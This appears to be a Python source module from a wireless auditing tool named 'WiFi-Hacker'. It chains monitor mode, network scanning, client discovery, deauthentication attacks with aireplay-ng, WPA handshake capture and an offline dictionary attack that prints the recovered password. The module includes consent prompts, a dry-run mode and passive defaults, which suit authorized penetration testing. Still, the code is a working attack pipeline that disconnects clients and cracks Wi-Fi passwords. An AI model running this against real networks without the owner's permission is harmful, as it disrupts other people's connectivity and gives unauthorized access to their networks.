"""The orchestration layer: recon → clients → deauth → handshake → audit → report.

Every step is a method so the flow is readable top to bottom and each phase can
be tested or called on its own. State that later steps need (monitor interface,
capture paths, pids) lives in ``Session``.
"""
from __future__ import annotations

import csv
import os
import signal
import time
from dataclasses import dataclass
from typing import Callable

from . import __version__
from . import console as ui
from .audit import AuditResult, run as run_audit
from .consent import Authorization
from .inspect_handshake import (AccessPoint, ScanSnapshot, parse_airodump_csv,
                                parse_aireplay_deauth, parse_handshake_header)
from .adapters import (Capabilities, InterfaceReport, inspect_interfaces,
                       print_inventory, profile_for, _yn)
from .interface import (WirelessInterface, check_kill, disable_monitor,
                        enable_monitor, set_channel)
from .pcap import HandshakeReport, detect as detect_handshake
from .report import Report, write_all
from .runner import CommandError, CommandRunner
from .strength import assess
from .wordlist import Wordlist, choose as choose_wordlist, resolve as resolve_wordlist


@dataclass
class SessionConfig:
    ssid: str | None = None
    bssid: str | None = None
    channel: int | None = None
    duration: int = 60
    band: str = "bg"
    deauth: str = "auto"          # auto | always | never
    deauth_count: int = 10
    deauth_timeout: int = 45
    wordlist: str | None = None
    engine: str = "auto"
    out_dir: str = "./wifi-hacker-runs"
    keep_monitor: bool = False
    capture: str | None = None      # reuse an existing .cap/.pcap instead of capturing
    probe: bool = False             # runtime monitor-mode round-trip per adapter
    passphrase: str | None = None   # verification mode (owner-supplied)
    dry_run: bool = False
    verbose: bool = True
    interactive: bool = True
    max_wordlist_lines: int = 400_000


def _now() -> float:
    return time.monotonic()


def tmp_wl(wordlist) -> str:
    return wordlist.path if wordlist else ""


class Session:
    def __init__(self, cfg: SessionConfig, auth: Authorization):
        self.cfg = cfg
        self.auth = auth
        self.runner = CommandRunner(dry_run=cfg.dry_run, verbose=cfg.verbose)
        self.iface: WirelessInterface | None = None
        self.iface_report: InterfaceReport | None = None
        self.adapters: list[InterfaceReport] = []
        self.wordlist_choice: str | None = None
        self.target: AccessPoint | None = None
        self.snapshot = ScanSnapshot()
        self.wordlist: Wordlist | None = None
        self.audit: AuditResult | None = None
        self.handshake: HandshakeReport | None = None
        self.deauth_sent = 0
        self.pcap_file: str | None = None
        self.timeline: list[dict] = []
        self.notes: list[str] = []
        self._t0 = _now()

        stamp = time.strftime("%Y%m%d-%H%M%S")
        safe = "".join(c if c.isalnum() or c in "-_" else "_"
                       for c in (cfg.ssid or "scan"))[:24]
        self.out_dir = os.path.abspath(os.path.join(cfg.out_dir, f"{safe}-{stamp}"))
        os.makedirs(self.out_dir, exist_ok=True)
        self.pcap = os.path.join(self.out_dir, "capture")
        self.scan_prefix = os.path.join(self.out_dir, "scan")
        self._procs: list = []

    # ------------------------------------------------------------- bookkeeping
    def log(self, phase: str, detail: str) -> None:
        self.timeline.append({"t": round(_now() - self._t0, 2),
                              "phase": phase, "detail": detail})
        ui.info(detail)

    def _fail(self, msg: str) -> None:
        ui.error(msg)
        raise SystemExit(1)

    # ---------------------------------------------------------------- 0. setup
    def choose_wordlist(self) -> str | None:
        """Step 1 — settle the wordlist before anything touches the radio."""
        ui.step("Wordlist for the offline password audit")
        choice = choose_wordlist(
            self.runner,
            explicit=self.cfg.wordlist,
            interactive=self.cfg.interactive,
        )
        self.wordlist_choice = choice
        if choice and choice != "__generate__":
            self.log("wordlist", f"using {choice}")
        else:
            ui.info("no installed wordlist: a targeted list will be generated "
                    "from the target SSID at the audit step")
            self.log("wordlist", "will generate from SSID")
        return choice

    def inspect_adapters(self) -> None:
        """Step 2 — what wireless hardware exists, which driver, and can it do the job?"""
        ui.step("Wireless hardware & driver capability check")

        reports = inspect_interfaces(self.runner, probe=self.cfg.probe)
        if not reports and self.cfg.dry_run:
            ui.warn("dry-run: pretending an AR9271-style adapter named wlan0 exists")
            demo = InterfaceReport(
                name="wlan0", driver="ath9k_htc", phy="phy0", bus="usb",
                chipset="demo adapter",
                profile=profile_for("ath9k_htc"),
                caps=Capabilities(monitor=True, injection=True, monitors_from_phy=True,
                                  channels_2ghz=list(range(1, 14)),
                                  channels_5ghz=[],
                                  probe_notes=["simulated by --dry-run"]),
            )
            demo.usable = True
            reports = [demo]
        if not reports:
            self._fail("no wireless interface found — is the Wi-Fi adapter plugged in?")

        self.adapters = reports
        print_inventory(reports)

        usable = [r for r in reports if r.usable]
        if not usable:
            self._fail("none of the adapters above can enter monitor mode; "
                       "the audit cannot continue")
        for r in usable:
            if r.caps.injection is False:
                ui.warn(f"{r.name} can capture but cannot inject deauth frames — "
                        f"the audit will run in passive mode "
                        f"(use --capture FILE for an existing handshake)")
                break

        if len(usable) == 1 or not self.cfg.interactive:
            chosen = usable[0]
            if len(usable) == 1:
                ui.info(f"using the only capable adapter: {chosen.name}")
        else:
            chosen = self._choose(usable)

        self.iface = WirelessInterface(
            name=chosen.name, phy=chosen.phy, driver=chosen.driver,
            mode=chosen.state, chipset=chosen.chipset,
        )
        self.iface_report = chosen
        self.log("hardware", f"{chosen.name} driver={chosen.driver or '?'} "
                             f"monitor={_yn(chosen.caps.monitor)} "
                             f"injection={_yn(chosen.caps.injection)}")
        if chosen.caps.injection is None and self.cfg.deauth == "auto":
            self.cfg.deauth = "never"
            ui.warn("injection is unverified; defaulting to passive capture. "
                    "Use --deauth always only for an explicitly authorized active test.")
        if chosen.caps.injection is False and self.cfg.deauth != "never":
            self.cfg.deauth = "never"
            ui.info("deauth set to 'never' because this driver cannot inject")

    def enable_monitor(self) -> None:
        """Step 3 — suspend interfering services and switch to monitor mode."""
        ui.step("Entering monitor mode")
        check_kill(self.runner)
        self.log("interface", "suspended interfering services")
        try:
            enable_monitor(self.runner, self.iface)  # type: ignore[arg-type]
        except RuntimeError as exc:
            self._fail(f"{exc}\n  the adapter reported monitor support but could not switch; "
                       f"try 'sudo airmon-ng check kill' and rerun")
        self.log("interface", f"monitor mode ready: {self.iface.monitor_name}")  # type: ignore[union-attr]

    def _choose(self, interfaces: list[InterfaceReport]) -> InterfaceReport:
        if not self.cfg.interactive:
            return interfaces[0]
        while True:
            try:
                raw = input(f"  {ui.cyan('?')} which adapter to use "
                            f"[1-{len(interfaces)}] (1): ").strip()
            except (EOFError, KeyboardInterrupt):
                print()
                return interfaces[0]
            if not raw:
                return interfaces[0]
            try:
                idx = int(raw) - 1
                if 0 <= idx < len(interfaces):
                    return interfaces[idx]
            except ValueError:
                for itf in interfaces:
                    if itf.name.lower() == raw.lower():
                        return itf
            ui.warn("invalid choice")

    # --------------------------------------------------------- 1. reconnaissance
    def scan(self) -> None:
        ui.step("Reconnaissance — scanning for networks")
        monitor = self.iface.monitor_name  # type: ignore[union-attr]
        ui.info(f"scanning for {self.cfg.duration}s on {monitor} (band={self.cfg.band})")

        proc = self.runner.popen(
            ["airodump-ng", "--band", self.cfg.band, "--write-interval", "1",
             "--output-format", "csv,pcap", "-w", self.scan_prefix, monitor],
            log_path=os.path.join(self.out_dir, "scan.log"),
            sudo=True,
        )
        self._procs.append(proc)
        if self.cfg.dry_run:
            ui.warn("dry-run: skipping the real scan window")
            time.sleep(0.2)
        try:
            deadline = time.time() + self.cfg.duration
            while time.time() < deadline:
                time.sleep(1)
                if proc.poll() is not None:
                    self._fail(f"scanner exited early (code {proc.returncode}); "
                               f"see {os.path.join(self.out_dir, 'scan.log')}")
                snap = self._read_scan()
                if snap and snap.access_points:
                    ui.progress_line(
                        f"  {ui.cyan('◎')} {len(snap.access_points)} networks, "
                        f"{len(snap.stations)} clients discovered… "
                        f"{int(deadline - time.time()):>3}s left")
                    self.snapshot.merge(snap)
        finally:
            self.runner.terminate(proc)
            self._procs.remove(proc)
        print()
        final_snapshot = self._read_scan()
        if final_snapshot is not None:
            self.snapshot.merge(final_snapshot)
        if self.cfg.dry_run and not self.snapshot.access_points:
            self._demo_scan()
        ui.ok(f"scan finished: {len(self.snapshot.access_points)} networks, "
              f"{len(self.snapshot.stations)} clients")
        if not self.cfg.dry_run and len(self.snapshot.access_points) <= 1:
            ui.warn("Few networks seen: try --duration 120; for 5 GHz use --band a "
                    "or --band abg. Keep scan.log and scan-01.csv for diagnosis.")
        self.log("recon", f"observed {len(self.snapshot.access_points)} APs")

    def _read_scan(self) -> ScanSnapshot | None:
        csv_path = self._latest_csv(self.scan_prefix)
        if not csv_path:
            return None
        try:
            with open(csv_path, encoding="utf-8", errors="replace") as fh:
                return parse_airodump_csv(fh.read())
        except OSError:
            return None

    @staticmethod
    def _latest_csv(prefix: str) -> str | None:
        d = os.path.dirname(prefix) or "."
        base = os.path.basename(prefix)
        candidates = [f for f in os.listdir(d) if f.startswith(base) and f.endswith(".csv")]
        if not candidates:
            return None
        candidates.sort()
        return os.path.join(d, candidates[-1])

    # ------------------------------------------------------------- 2. selection
    def _demo_scan(self) -> None:
        """Simulated recon data so --dry-run can demo the whole flow."""
        from .inspect_handshake import parse_airodump_csv
        sample = (
            "BSSID, First time seen, Last time seen, channel, Speed, Privacy, Cipher, "
            "Authentication, Power, # beacons, # IV, LAN IP, ID-length, ESSID, Key\n"
            "02:00:00:00:01:00, 2026-01-01 00:00:00, 2026-01-01 00:00:25,  6,  54, WPA2, "
            "CCMP, PSK, -41, 210, 0, 0. 0. 0. 0,   7, DemoNet, \n\n"
            "Station MAC, First time seen, Last time seen, Power, # packets, BSSID, "
            "Probed ESSIDs\n\n"
            "02:00:00:00:02:00, 2026-01-01 00:00:05, 2026-01-01 00:00:25, -47, 12, "
            "02:00:00:00:01:00, DemoNet\n"
        )
        self.snapshot = parse_airodump_csv(sample)
        self.notes.append("dry-run: network list is simulated demo data")

    def choose_target(self) -> None:
        ui.step("Selecting the target network")
        if self.cfg.dry_run and not self.snapshot.access_points:
            self._demo_scan()
        if not self.snapshot.access_points:
            self._fail("no networks were found — move closer to the router and retry")
        aps = sorted(self.snapshot.access_points,
                     key=lambda a: (a.essid == "", -a.beacons))
        if self.cfg.bssid:
            found = self.snapshot.find_ap(bssid=self.cfg.bssid)
            if not found:
                self._fail(f"BSSID {self.cfg.bssid} was not seen during the scan")
            self.target = found
        elif self.cfg.ssid:
            found = self.snapshot.find_ap(ssid=self.cfg.ssid)
            if not found:
                matches = [a for a in aps if self.cfg.ssid.lower() in a.essid.lower()]
                if matches:
                    found = matches[0]
                else:
                    self._fail(f"SSID {self.cfg.ssid!r} was not found in the scan")
            self.target = found
        elif self.cfg.interactive:
            self.print_targets(aps)
            self.target = self._prompt_target(aps)
        else:
            self.target = aps[0]

        if self.target is None:
            self._fail("no target selected")
        if not self.cfg.dry_run:
            from .consent import confirm_target
            grant = confirm_target(self.target.bssid, self.target.essid,
                                   self.auth.operator, interactive=self.cfg.interactive)
            self.auth.network_owner = grant.get("owner", "")
            self.auth.target_ssid = self.target.essid or None
        if self.cfg.channel:
            self.target.channel = self.cfg.channel
        ui.ok(f"target: {ui.bold(self.target.essid or '(hidden)')} "
              f"[{self.target.bssid}] ch {self.target.channel} "
              f"({self.target.security})")
        if self.target.is_open:
            ui.warn("this network is open — there is no password to audit")
        self.log("target", f"{self.target.essid} / {self.target.bssid} "
                           f"ch{self.target.channel}")

    def print_targets(self, aps: list[AccessPoint]) -> None:
        rows = []
        for i, ap in enumerate(aps, 1):
            rows.append([i, ap.essid or "(hidden)", ap.bssid, ap.channel,
                         ap.security, f"{ap.power} dBm", ap.beacons])
        print(ui.table(["#", "SSID", "BSSID", "Ch", "Security", "Signal", "Beacons"], rows))

    def _prompt_target(self, aps: list[AccessPoint]) -> AccessPoint:
        while True:
            try:
                raw = input(f"  {ui.cyan('?')} choose target # (1): ").strip()
            except EOFError:
                return aps[0]
            raw = raw or "1"
            try:
                idx = int(raw) - 1
                if 0 <= idx < len(aps):
                    return aps[idx]
            except ValueError:
                # allow selecting by SSID name
                for ap in aps:
                    if ap.essid.lower() == raw.lower():
                        return ap
            ui.warn("invalid choice — enter a number from the table")

    # ---------------------------------------------------------- 3. client discovery
    def discover_clients(self) -> list:
        """A short passive scan while hopping to the target channel."""
        ui.step("Client discovery")
        monitor = self.iface.monitor_name  # type: ignore[union-attr]
        # Make sure we are on the right channel so clients show up fast.
        set_channel(self.runner, monitor, self.target.channel)  # type: ignore[union-attr]
        window = max(8, min(20, self.cfg.duration // 2 or 10))
        proc = self.runner.popen(
            ["airodump-ng", "--channel", str(self.target.channel),
             "--bssid", self.target.bssid, "--write-interval", "1",
             "--output-format", "csv", "-w", self.scan_prefix + "-target", monitor],
            log_path=os.path.join(self.out_dir, "clients.log"),
            sudo=True,
        )
        self._procs.append(proc)
        try:
            if self.cfg.dry_run:
                ui.warn("dry-run: skipping the client-discovery window")
            else:
                ui.sleep_with_countdown(window, "listening for clients")
        finally:
            self.runner.terminate(proc)
            self._procs.remove(proc)

        snap = self._read_scan_prefix(self.scan_prefix + "-target") or self.snapshot
        clients = snap.clients_of(self.target.bssid)  # type: ignore[union-attr]
        if self.cfg.dry_run and not clients:
            clients = [c for c in self.snapshot.stations
                       if c.uplink.upper() == self.target.bssid.upper()]  # type: ignore[union-attr]
        if clients:
            ui.ok(f"{len(clients)} client(s) associated with the target")
            rows = [[c.bssid, c.power, c.packets, (c.probes or "—")[:26]] for c in clients]
            print(ui.table(["client MAC", "signal", "packets", "probes"], rows))
        else:
            ui.warn("no clients seen on the target channel")
            ui.info("you can point the client filter manually or rely on an existing handshake")
        self.log("clients", f"{len(clients)} client(s) discovered")
        return clients

    def _read_scan_prefix(self, prefix: str) -> ScanSnapshot | None:
        csv_path = self._latest_csv(prefix)
        if not csv_path:
            return None
        try:
            with open(csv_path, encoding="utf-8", errors="replace") as fh:
                return parse_airodump_csv(fh.read())
        except OSError:
            return None

    # --------------------------------------------------- 4. deauth + handshake
    def capture_handshake(self, clients: list) -> HandshakeReport:
        ui.step("Handshake capture")
        monitor = self.iface.monitor_name  # type: ignore[union-attr]
        if self.cfg.dry_run and not self.cfg.capture:
            ui.warn("dry-run: simulating a captured 4-way handshake")
            self.handshake = HandshakeReport(
                bssid=self.target.bssid.upper(), client="02:00:00:00:02:00",  # type: ignore[union-attr]
                eapol_frames=4, complete=True, method="dry-run",
                eapol_messages=[1, 2, 3, 4])
            self.pcap_file = None
            self.deauth_sent = self.cfg.deauth_count if self.cfg.deauth != "never" else 0
            self.notes.append("dry-run: handshake detection simulated")
            return self.handshake
        if self.cfg.capture:
            if not os.path.exists(self.cfg.capture):
                self._fail(f"capture file not found: {self.cfg.capture}")
            self.pcap_file = self.cfg.capture
            self.handshake = detect_handshake(self.runner, self.pcap_file,
                                              self.target.bssid)  # type: ignore[union-attr]
            self.handshake.method += " (existing capture)"
            if self.handshake.complete:
                ui.ok(f"existing capture already contains a handshake: {self.pcap_file}")
            else:
                ui.warn("existing capture has no complete handshake — capturing a new one")
                self.pcap_file = None
            if self.pcap_file:
                return self.handshake

        capture_proc = self.runner.popen(
            ["airodump-ng", "--channel", str(self.target.channel),  # type: ignore[union-attr]
             "--bssid", self.target.bssid, "--write-interval", "1",  # type: ignore[union-attr]
             "--output-format", "pcap,csv", "-w", self.pcap, monitor],
            log_path=os.path.join(self.out_dir, "capture.log"),
            sudo=True,
        )
        self._procs.append(capture_proc)
        time.sleep(2)
        set_channel(self.runner, monitor, self.target.channel)  # type: ignore[union-attr]

        should_deauth = self.cfg.deauth == "always" or (
            self.cfg.deauth == "auto" and bool(clients))
        if should_deauth:
            self.deauth_sent = self._run_deauth(clients)
        else:
            ui.info("passive capture window (no deauth) — waiting for a natural handshake")

        self.handshake = self._wait_for_handshake(capture_proc)
        self.runner.terminate(capture_proc)
        self._procs.remove(capture_proc)

        self.pcap_file = self._latest_capture()
        # Inspect again after termination flushes the capture writer.
        if self.pcap_file:
            self.handshake = detect_handshake(self.runner, self.pcap_file, self.target.bssid)
        if self.handshake.complete:
            ui.ok("4-way handshake captured")
        else:
            ui.warn("no complete handshake captured in this run")
        self.log("handshake", f"complete={self.handshake.complete} "
                              f"frames={self.handshake.eapol_frames}")
        return self.handshake

    def _run_deauth(self, clients: list) -> int:
        target = self.target
        victims = [c.bssid for c in clients] or [None] * 10
        total = 0
        for mac in victims:
            if total >= self.cfg.deauth_count:
                break
            argv = ["aireplay-ng", "--deauth", str(self.cfg.deauth_count),
                    "-a", target.bssid]  # type: ignore[union-attr]
            if mac:
                argv += ["-c", mac]
            argv.append(self.iface.monitor_name)  # type: ignore[union-attr]
            with ui.Spinner("sending deauth frames" +
                            (f" to {mac}" if mac else " (broadcast)")):
                res = self.runner.run(argv, sudo=True, quiet=True,
                                      timeout=self.cfg.deauth_timeout)
            sent = parse_aireplay_deauth((res.stdout or "") + (res.stderr or ""))
            total += sent or self.cfg.deauth_count
            if not res.ok and "no such" in (res.stderr or "").lower():
                break
        if total:
            ui.ok(f"{total} deauthentication frame(s) sent")
            ui.warn("clients on the target network were briefly disconnected")
        self.log("deauth", f"{total} frame(s) sent")
        return total

    def _wait_for_handshake(self, capture_proc) -> HandshakeReport:
        deadline = time.time() + max(30, self.cfg.deauth_timeout)
        report = HandshakeReport(bssid=self.target.bssid)  # type: ignore[union-attr]
        while time.time() < deadline:
            pcap = self._latest_capture()
            if pcap:
                report = detect_handshake(self.runner, pcap, self.target.bssid)  # type: ignore[union-attr]
                if report.complete or report.pmkid:
                    print()
                    ui.ok(f"handshake detected in {os.path.basename(pcap)}")
                    return report
            ui.progress_line(
                f"  {ui.cyan('◎')} polling for handshake… {int(deadline - time.time()):>3}s left")
            time.sleep(1.5)
        print()
        pcap = self._latest_capture()
        if pcap:
            report = detect_handshake(self.runner, pcap, self.target.bssid)  # type: ignore[union-attr]
        return report

    def _latest_capture(self) -> str | None:
        if self.cfg.dry_run and not self.pcap_file:
            return None
        if self.pcap_file and os.path.exists(self.pcap_file):
            return self.pcap_file
        candidates = sorted(
            os.path.join(self.out_dir, f) for f in os.listdir(self.out_dir)
            if f.startswith("capture") and (f.endswith(".cap") or f.endswith(".pcap"))
        )
        if not candidates:
            return None
        # airodump-ng rewrites the same file; newest is the most complete
        return max(candidates, key=os.path.getmtime)

    # -------------------------------------------------------- 5. password audit
    def audit_password(self) -> AuditResult:
        ui.step("Offline password audit")
        self.wordlist = resolve_wordlist(
            self.runner,
            explicit=self.wordlist_choice or self.cfg.wordlist,
            ssid=self.target.essid,  # type: ignore[union-attr]
            out_dir=self.out_dir,
            max_lines=self.cfg.max_wordlist_lines,
        )
        if self.cfg.dry_run:
            from .audit import AuditResult as _AR
            if self.cfg.passphrase:
                self.audit = _AR(key=self.cfg.passphrase, status="found",
                                 engine="dry-run", wordlist=tmp_wl(self.wordlist),
                                 notes="dry-run simulation")
            else:
                self.audit = _AR(status="not_in_wordlist", engine="dry-run",
                                 wordlist=tmp_wl(self.wordlist),
                                 notes="dry-run simulation")
            ui.warn(f"dry-run: audit result simulated ({self.audit.status})")
        elif self.cfg.passphrase:
            self.audit = self._verify_passphrase(self.cfg.passphrase)
        else:
            pcap = self._latest_capture()
            if not pcap or not self.handshake or not (self.handshake.complete or self.handshake.pmkid):
                ui.warn("no usable handshake — skipping the dictionary audit")
                self.audit = AuditResult(status="no_handshake", engine="none",
                                         notes="handshake missing")
            else:
                self.audit = run_audit(
                    self.runner, pcap, self.wordlist, self.out_dir,
                    bssid=self.target.bssid,  # type: ignore[union-attr]
                    essid=self.target.essid,  # type: ignore[union-attr]
                    engine=self.cfg.engine,
                )
        self.log("audit", f"{self.audit.engine}: {self.audit.status}")
        return self.audit

    def _verify_passphrase(self, passphrase: str) -> AuditResult:
        """Owner-supplied verification: test a specific passphrase instead of a list."""
        tmp = os.path.join(self.out_dir, "verify.txt")
        with open(tmp, "w", encoding="utf-8") as fh:
            fh.write(passphrase + "\n")
        pcap = self._latest_capture()
        wl = Wordlist(tmp, "owner-verification", 1)
        result = run_audit(self.runner, pcap or "", wl, self.out_dir,
                           bssid=self.target.bssid, essid=self.target.essid,  # type: ignore[union-attr]
                           engine="aircrack-ng")
        if result.found:
            ui.ok("the supplied passphrase matches this network")
        else:
            ui.info("the supplied passphrase is not this network's password")
        return result

    # ------------------------------------------------------------- 6. wrap up
    def finish(self, clients: list | None = None, deauth_sent: int = 0) -> list[str]:
        ui.step("Writing the report")
        target = self.target
        strength = assess(self.audit.key if self.audit else None,
                          self.audit.status if self.audit else None)
        report = Report(
            authorization=self.auth.to_dict(),
            target={**target.to_dict(), "ssid": target.essid,  # type: ignore[union-attr]
                    "bssid": target.bssid.upper()},  # type: ignore[union-attr]
            network={
                "interface": self.iface.name if self.iface else "",
                "monitor_interface": self.iface.monitor_name if self.iface else "",
                "driver": self.iface.driver if self.iface else "",
                "adapter": self.iface_report.to_dict() if self.iface_report else {},
                "adapters_seen": [a.to_dict() for a in self.adapters],
                "tool_version": __version__,
            },
            wordlist=self.wordlist.to_dict() if self.wordlist else {},
            scan=[a.to_dict() for a in self.snapshot.access_points],
            clients=[c.to_dict() for c in (clients or [])],
            handshake={
                **(self.handshake.to_dict() if self.handshake else {}),
                "pcap": os.path.basename(self.pcap_file or ""),
                "deauth_packets": self.deauth_sent or deauth_sent,
            },
            audit=self.audit.to_dict() if self.audit else {},
            strength=strength,
            timeline=self.timeline,
            notes=self.notes + [
                f"scan window: {self.cfg.duration}s on band {self.cfg.band}",
                "offline audit performed locally; no traffic left the machine",
            ],
        )
        paths = write_all(report, self.out_dir)
        for p in paths:
            ui.ok(p)
        return paths

    # ---------------------------------------------------------------- cleanup
    def cleanup(self) -> None:
        for proc in list(self._procs):
            self.runner.terminate(proc)
        self._procs.clear()
        if self.iface and self.iface.monitor_name and not self.cfg.keep_monitor:
            try:
                disable_monitor(self.runner, self.iface.monitor_name, self.iface.name)
            except Exception:  # pragma: no cover - cleanup must not raise
                pass

    def run(self) -> int:
        ui.reset_steps(total=9)
        print(ui.bold(ui.magenta("\n  WiFi-Hacker v" + __version__)) +
              ui.dim("  — authorized wireless security audit"))
        print(ui.dim(f"  output directory: {self.out_dir}"))
        try:
            # 1) wordlist  2) hardware/driver capability  3) monitor mode
            # 4) scan      5) pick the network           6) rest of the audit
            self.choose_wordlist()
            self.inspect_adapters()
            self.enable_monitor()
            self.scan()
            self.choose_target()
            clients = self.discover_clients()
            deauth_sent = 0
            self.capture_handshake(clients)
            self.audit_password()
            self.finish(clients, self.deauth_sent)
        except KeyboardInterrupt:
            print()
            ui.warn("interrupted by the operator — cleaning up")
            return 130
        except CommandError as exc:
            ui.error(str(exc))
            return 1
        finally:
            self.cleanup()
        key = self.audit.key if self.audit else None
        print()
        if key:
            print(ui.green(ui.bold("  Password recovered: ")) + ui.bold(key))
        elif self.audit and self.audit.status in {"not_in_wordlist", "no_handshake"}:
            print(ui.yellow("  No password was recovered in this run."))
        return 0
